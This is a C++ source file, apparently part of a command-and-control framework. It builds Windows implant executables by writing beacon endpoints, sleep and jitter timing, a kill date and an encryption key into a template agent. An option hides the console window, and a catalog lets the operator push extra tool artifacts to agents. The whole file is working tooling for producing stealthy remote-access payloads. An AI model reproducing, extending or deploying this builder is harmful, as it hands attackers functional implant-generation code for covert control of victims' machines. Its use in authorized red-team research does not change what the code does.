#include "builder.hpp"

#include <openssl/evp.h>

#include <algorithm>
#include <cstring>
#include <filesystem>
#include <fstream>
#include <mutex>
#include <set>
#include <unordered_map>

#include "crypto.hpp"
#include "util.hpp"

namespace rc {

namespace {

namespace fs = std::filesystem;

constexpr char kSlotMagic[7] = {'R', 'C', 'C', 'F', 'G', '2', '!'};
constexpr uint8_t kSlotVersion = 1;
constexpr size_t kSlotSize = 8192;
constexpr size_t kSlotPrefix = 12;  // magic(7) + version(1) + length(4)

constexpr int64_t kMaxToolFile = 64LL * 1024 * 1024;
constexpr int kPwdIterations = 210000;
constexpr size_t kPwdSaltSize = 16;

uint16_t read_u16_le(const unsigned char* p) {
  return static_cast<uint16_t>(p[0] | (p[1] << 8));
}

uint32_t read_u32_le(const unsigned char* p) {
  return static_cast<uint32_t>(p[0]) | (static_cast<uint32_t>(p[1]) << 8) |
         (static_cast<uint32_t>(p[2]) << 16) | (static_cast<uint32_t>(p[3]) << 24);
}

void write_u16_le(unsigned char* p, uint16_t v) {
  p[0] = static_cast<unsigned char>(v & 0xff);
  p[1] = static_cast<unsigned char>((v >> 8) & 0xff);
}

void write_u32_le(unsigned char* p, uint32_t v) {
  p[0] = static_cast<unsigned char>(v & 0xff);
  p[1] = static_cast<unsigned char>((v >> 8) & 0xff);
  p[2] = static_cast<unsigned char>((v >> 16) & 0xff);
  p[3] = static_cast<unsigned char>((v >> 24) & 0xff);
}

bool read_file(const std::string& path, std::string& out, std::string& err) {
  std::ifstream f(path, std::ios::binary);
  if (!f) {
    err = "cannot open template: " + path;
    return false;
  }
  f.seekg(0, std::ios::end);
  const std::streamoff len = f.tellg();
  if (len < 0 || len > 64LL * 1024 * 1024) {
    err = "template size out of range";
    return false;
  }
  out.resize(static_cast<size_t>(len));
  f.seekg(0, std::ios::beg);
  if (len > 0) f.read(out.data(), len);
  return true;
}

bool read_tool_file(const fs::path& path, std::string& out, std::string& err) {
  std::ifstream f(path, std::ios::binary);
  if (!f) {
    err = "cannot read " + path.string();
    return false;
  }
  f.seekg(0, std::ios::end);
  const std::streamoff len = f.tellg();
  if (len < 0 || len > kMaxToolFile) {
    err = path.filename().string() + " exceeds the 64 MB per-artifact limit";
    return false;
  }
  out.resize(static_cast<size_t>(len));
  f.seekg(0, std::ios::beg);
  if (len > 0) f.read(out.data(), len);
  return true;
}

std::string safe_filename(const std::string& name, const std::string& tag) {
  std::string base;
  for (const char c : name) {
    const bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                    (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
    base.push_back(ok ? c : '_');
  }
  while (!base.empty() && base.front() == '.') base.erase(base.begin());
  if (base.size() > 64) base.resize(64);
  if (base.empty()) base = "payload";
  if (base.size() < 4 || base.substr(base.size() - 4) != ".exe") base += ".exe";
  (void)tag;
  return base;
}

bool valid_tool_id(const std::string& id) {
  if (id.empty() || id.size() > 32) return false;
  for (const char c : id) {
    const bool ok = (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-' || c == '_';
    if (!ok) return false;
  }
  return true;
}

bool safe_rel_path(const std::string& rel) {
  if (rel.empty() || rel.size() > 512) return false;
  if (rel.front() == '/' || rel.front() == '\\') return false;
  if (rel.find("..") != std::string::npos) return false;
  for (const char c : rel) {
    if (static_cast<unsigned char>(c) < 0x20) return false;
  }
  return true;
}

bool set_gui_subsystem(std::string& image, std::string& err) {
  if (image.size() < 0x40) {
    err = "template is too small to be a PE image";
    return false;
  }
  auto* raw = reinterpret_cast<unsigned char*>(image.data());
  if (raw[0] != 'M' || raw[1] != 'Z') {
    err = "template is not a PE image (missing MZ)";
    return false;
  }
  const uint32_t pe_off = read_u32_le(raw + 0x3c);
  if (pe_off > image.size() || image.size() - pe_off < 24 + 70) {
    err = "template PE header is truncated";
    return false;
  }
  if (std::memcmp(raw + pe_off, "PE\0\0", 4) != 0) {
    err = "template is not a PE image (missing PE signature)";
    return false;
  }
  const size_t opt = static_cast<size_t>(pe_off) + 24;
  const uint16_t magic = read_u16_le(raw + opt);
  if (magic != 0x10b && magic != 0x20b) {
    err = "template has an unknown PE optional header";
    return false;
  }
  // Subsystem sits at the same offset in PE32 and PE32+ optional headers.
  write_u16_le(raw + opt + 68, 2);  // IMAGE_SUBSYSTEM_WINDOWS_GUI
  return true;
}

bool derive_password_key(const std::string& password, const uint8_t* salt, size_t salt_len,
                         int iterations, std::vector<uint8_t>& key, std::string& err) {
  key.assign(32, 0);
  if (PKCS5_PBKDF2_HMAC(password.data(), static_cast<int>(password.size()), salt,
                        static_cast<int>(salt_len), iterations, EVP_sha256(),
                        static_cast<int>(key.size()), key.data()) != 1) {
    err = "PBKDF2 failed";
    return false;
  }
  return true;
}

std::string password_verifier(const std::vector<uint8_t>& key) {
  return sha256_hex("rc-pwd-v1:" + std::string(key.begin(), key.end()));
}

// ------------------------------------------------------------- tool catalog

struct CachedTool {
  std::string stamp;
  ToolInfo info;
};

std::mutex g_tool_mu;
std::unordered_map<std::string, CachedTool> g_tool_cache;

// Every file's relative path, size and mtime. Any edit to the directory changes
// the stamp, which invalidates the cached manifest and hashes.
std::string dir_stamp(const fs::path& dir) {
  std::error_code ec;
  std::vector<std::string> parts;
  for (fs::recursive_directory_iterator it(dir, ec), end; !ec && it != end;
       it.increment(ec)) {
    std::error_code fec;
    if (!it->is_regular_file(fec)) continue;
    const auto rel = fs::relative(it->path(), dir, fec);
    if (fec) continue;
    const auto size = it->file_size(fec);
    const auto mtime = it->last_write_time(fec).time_since_epoch().count();
    parts.push_back(rel.generic_string() + "|" + std::to_string(size) + "|" +
                    std::to_string(mtime));
  }
  std::sort(parts.begin(), parts.end());
  std::string out;
  for (const auto& p : parts) out += p + ";";
  return out;
}

ToolInfo scan_tool_uncached(const std::string& root, const std::string& id) {
  std::error_code ec;
  const fs::path dir = fs::path(root) / id;

  ToolInfo info;
  info.id = id;
  info.name = id;

  const fs::path manifest_path = dir / "manifest.json";
  nlohmann::json m;
  {
    std::ifstream f(manifest_path, std::ios::binary);
    if (!f) {
      info.reason = "manifest.json missing";
      return info;
    }
    try {
      m = nlohmann::json::parse(f);
    } catch (const std::exception&) {
      info.reason = "manifest.json is not valid JSON";
      return info;
    }
  }
  if (!m.is_object()) {
    info.reason = "manifest.json must be an object";
    return info;
  }
  info.name = m.value("name", id);
  info.description = m.value("description", "");
  info.entry = m.value("entry", "");
  info.run = m.value("run", "");
  info.artifact = m.value("artifact", "");
  info.source = m.value("source", "");
  info.ref = m.value("ref", "");
  info.license = m.value("license", "");

  if (m.contains("unavailable") && m["unavailable"].is_string()) {
    const std::string why = m["unavailable"].get<std::string>();
    if (!why.empty()) {
      info.reason = why;
      return info;
    }
  }

  std::set<std::string> present;
  for (fs::recursive_directory_iterator it(dir, ec), end; !ec && it != end;
       it.increment(ec)) {
    if (!it->is_regular_file(ec)) continue;
    const fs::path rel = fs::relative(it->path(), dir, ec);
    if (ec) break;
    const std::string rel_str = rel.generic_string();
    if (rel_str == "manifest.json") continue;
    if (rel_str.rfind("..", 0) == 0) continue;
    present.insert(rel_str);
  }

  if (info.artifact.empty()) {
    info.artifact = info.entry;
    if (info.artifact.empty() && present.size() == 1) info.artifact = *present.begin();
  }

  std::vector<std::string> required;
  if (m.contains("requires") && m["requires"].is_array()) {
    for (const auto& r : m["requires"]) {
      if (r.is_string()) required.push_back(r.get<std::string>());
    }
  } else if (!info.artifact.empty()) {
    required.push_back(info.artifact);
  }

  for (const auto& rel : present) {
    const fs::path p = dir / rel;
    ToolFileInfo f;
    f.rel = rel;
    const auto size = fs::file_size(p, ec);
    f.size = ec ? 0 : static_cast<int64_t>(size);
    std::string blob;
    std::string err;
    if (read_tool_file(p, blob, err)) f.sha256 = sha256_hex(blob);
    info.files.push_back(std::move(f));
  }

  std::vector<std::string> missing;
  for (const auto& req : required) {
    bool found = present.count(req) != 0;
    if (!found) {
      for (const auto& f : info.files) {
        if (fs::path(f.rel).filename().string() == req) {
          found = true;
          break;
        }
      }
    }
    if (!found) missing.push_back(req);
  }

  int64_t artifact_size = -1;
  if (!info.artifact.empty()) {
    for (const auto& f : info.files) {
      if (f.rel == info.artifact) {
        artifact_size = f.size;
        break;
      }
    }
  }

  if (!missing.empty()) {
    std::string list;
    for (const auto& name : missing) {
      if (!list.empty()) list += ", ";
      list += name;
    }
    info.reason = "missing " + list + " — drop it into tools/" + id + "/";
  } else if (info.artifact.empty() || !safe_rel_path(info.artifact)) {
    info.reason = "manifest names no valid artifact";
  } else if (artifact_size < 0) {
    info.reason = "missing artifact " + info.artifact + " — drop it into tools/" + id + "/";
  } else if (artifact_size == 0) {
    info.reason = "artifact " + info.artifact + " is empty";
  } else if (artifact_size > kMaxToolFile) {
    info.reason = "artifact exceeds the 64 MB push limit";
  } else {
    info.size = artifact_size;
    info.available = true;
  }
  return info;
}

}  // namespace

bool normalize_endpoints(nlohmann::json& endpoints, std::string* err) {
  auto fail = [&](const std::string& m) {
    if (err) *err = m;
    return false;
  };
  if (!endpoints.is_array() || endpoints.empty()) {
    return fail("endpoints must be a non-empty array");
  }
  if (endpoints.size() > 8) return fail("at most 8 endpoints");

  nlohmann::json out = nlohmann::json::array();
  for (const auto& e : endpoints) {
    if (!e.is_object()) return fail("each endpoint must be an object");
    const std::string kind = e.value("kind", "");
    if (kind != "https" && kind != "wss" && kind != "tcp") {
      return fail("endpoint kind must be https, wss or tcp");
    }
    std::string host = e.value("host", "");
    if (host.empty() || host.size() > 253) return fail("endpoint host length invalid");
    for (const char c : host) {
      if (c == ' ' || c == '/' || c == '\\' || c == '\t' || c == '\r' || c == '\n') {
        return fail("endpoint host contains invalid characters");
      }
    }
    if (!e.contains("port") || !e["port"].is_number_integer()) {
      return fail("endpoint port must be an integer");
    }
    const int port = e["port"].get<int>();
    if (port < 1 || port > 65535) return fail("endpoint port out of range 1..65535");

    std::string path = e.value("path", "");
    if (kind == "https" && path.empty()) path = "/api/v2/beacon";
    if (kind == "wss" && path.empty()) path = "/ws";
    if (kind == "tcp") path.clear();
    if (!path.empty()) {
      if (path.size() > 128 || path.front() != '/') return fail("endpoint path invalid");
      for (const char c : path) {
        if (c == ' ' || c == '\t' || c == '\r' || c == '\n') {
          return fail("endpoint path contains whitespace");
        }
      }
    }

    out.push_back({{"kind", kind},
                   {"host", host},
                   {"port", port},
                   {"path", path},
                   {"tls", kind != "tcp"}});
  }

  std::set<std::string> seen;
  for (const auto& e : out) {
    const std::string key = e["kind"].get<std::string>() + e["host"].get<std::string>();
    if (!seen.insert(key).second) return fail("duplicate endpoint kind/host");
  }

  endpoints = std::move(out);
  return true;
}

std::optional<ToolInfo> scan_tool(const std::string& root, const std::string& id) {
  if (!valid_tool_id(id)) return std::nullopt;
  std::error_code ec;
  const fs::path dir = fs::path(root) / id;
  if (!fs::is_directory(dir, ec)) return std::nullopt;

  const std::string stamp = dir_stamp(dir);
  const std::string key = root + "|" + id;
  {
    std::lock_guard<std::mutex> lk(g_tool_mu);
    auto it = g_tool_cache.find(key);
    if (it != g_tool_cache.end() && it->second.stamp == stamp) return it->second.info;
  }

  ToolInfo info = scan_tool_uncached(root, id);
  {
    std::lock_guard<std::mutex> lk(g_tool_mu);
    g_tool_cache[key] = CachedTool{stamp, info};
  }
  return info;
}

std::vector<ToolInfo> scan_tools(const std::string& root) {
  std::vector<ToolInfo> out;
  std::error_code ec;
  if (!fs::is_directory(root, ec)) return out;

  std::vector<std::string> ids;
  for (fs::directory_iterator it(root, ec), end; !ec && it != end; it.increment(ec)) {
    if (!it->is_directory(ec)) continue;
    const std::string id = it->path().filename().string();
    if (valid_tool_id(id)) ids.push_back(id);
  }
  std::sort(ids.begin(), ids.end());
  for (const auto& id : ids) {
    if (auto t = scan_tool(root, id)) out.push_back(std::move(*t));
  }
  return out;
}

bool read_tool_artifact(const std::string& root, const ToolInfo& tool, std::string& out,
                        std::string& err) {
  if (!tool.available) {
    err = tool.reason.empty() ? "tool is not available" : tool.reason;
    return false;
  }
  if (!valid_tool_id(tool.id) || !safe_rel_path(tool.artifact)) {
    err = "tool has no valid artifact";
    return false;
  }
  if (!read_tool_file(fs::path(root) / tool.id / tool.artifact, out, err)) return false;
  if (out.empty()) {
    err = "artifact is empty";
    return false;
  }
  return true;
}

std::optional<Payload> build_payload(Store& store, const Config& cfg, const BuildSpec& spec,
                                     const std::string& actor, std::string& err) {
  err.clear();
  nlohmann::json endpoints = spec.endpoints;
  if (!normalize_endpoints(endpoints, &err)) return std::nullopt;

  if (spec.sleep_s < 1 || spec.sleep_s > 3600) {
    err = "sleep out of range 1..3600";
    return std::nullopt;
  }
  if (spec.jitter < 0 || spec.jitter > 90) {
    err = "jitter out of range 0..90";
    return std::nullopt;
  }

  const bool use_password = !spec.password.empty();
  if (use_password && (spec.password.size() < 4 || spec.password.size() > 128)) {
    err = "password must be 4..128 characters";
    return std::nullopt;
  }

  std::string image;
  if (!read_file(cfg.template_path, image, err)) return std::nullopt;

  const std::string magic(kSlotMagic, sizeof(kSlotMagic));
  const size_t pos = image.find(magic);
  if (pos == std::string::npos) {
    err = "template has no config slot (rebuild the agent template)";
    return std::nullopt;
  }
  if (pos + kSlotPrefix + kSlotSize > image.size()) {
    err = "template config slot is truncated";
    return std::nullopt;
  }

  const std::string tag = random_bytes_hex(8);

  Store::PayloadFlags flags;
  flags.hidden_console = spec.hidden_console;
  flags.tls_verify = spec.tls_verify;

  std::string psk;
  if (use_password) {
    std::vector<uint8_t> salt = random_bytes(kPwdSaltSize);
    std::vector<uint8_t> key;
    if (!derive_password_key(spec.password, salt.data(), salt.size(), kPwdIterations, key,
                             err)) {
      return std::nullopt;
    }
    psk = hex_encode(key);
    flags.password_protected = true;
    flags.pwd_salt = hex_encode(salt);
    flags.pwd_iter = kPwdIterations;
    flags.pwd_verifier = password_verifier(key);
  } else {
    psk = random_bytes_hex(32);
  }

  nlohmann::json config = {{"tag", tag},
                           {"psk", psk},
                           {"endpoints", endpoints},
                           {"sleep", spec.sleep_s},
                           {"jitter", spec.jitter},
                           {"kill_date", spec.kill_date},
                           {"tls_verify", spec.tls_verify},
                           {"ver", "0.1.0"}};
  const std::string blob = config.dump();
  if (blob.size() > kSlotSize) {
    err = "config exceeds 8192 bytes";
    return std::nullopt;
  }

  auto* raw = reinterpret_cast<unsigned char*>(image.data());
  std::memcpy(raw + pos, kSlotMagic, sizeof(kSlotMagic));
  raw[pos + 7] = kSlotVersion;
  write_u32_le(raw + pos + 8, static_cast<uint32_t>(blob.size()));
  std::memcpy(raw + pos + kSlotPrefix, blob.data(), blob.size());
  std::memset(raw + pos + kSlotPrefix + blob.size(), 0, kSlotSize - blob.size());

  if (spec.hidden_console && !set_gui_subsystem(image, err)) return std::nullopt;

  std::error_code ec;
  std::filesystem::create_directories(cfg.payload_dir, ec);
  const std::string disk_path = cfg.payload_dir + "/" + tag + ".exe";
  {
    std::ofstream f(disk_path, std::ios::binary | std::ios::trunc);
    if (!f) {
      err = "cannot write artifact to " + disk_path;
      return std::nullopt;
    }
    f.write(image.data(), static_cast<std::streamsize>(image.size()));
    if (!f) {
      err = "short write on " + disk_path;
      return std::nullopt;
    }
  }

  const std::string name = spec.name.empty() ? "payload-" + tag : spec.name;
  return store.create_payload(tag, psk, name, endpoints.dump(), spec.sleep_s, spec.jitter,
                              spec.kill_date, flags, safe_filename(name, tag),
                              static_cast<int64_t>(image.size()), sha256_hex(image), actor);
}

bool verify_payload_password(const Payload& payload, const std::string& password) {
  if (!payload.password_protected || payload.pwd_iter <= 0) return false;
  const auto salt = hex_decode(payload.pwd_salt);
  if (salt.empty()) return false;
  std::vector<uint8_t> key;
  std::string err;
  if (!derive_password_key(password, salt.data(), salt.size(), payload.pwd_iter, key, err)) {
    return false;
  }
  return password_verifier(key) == payload.pwd_verifier;
}

}  // namespace rc
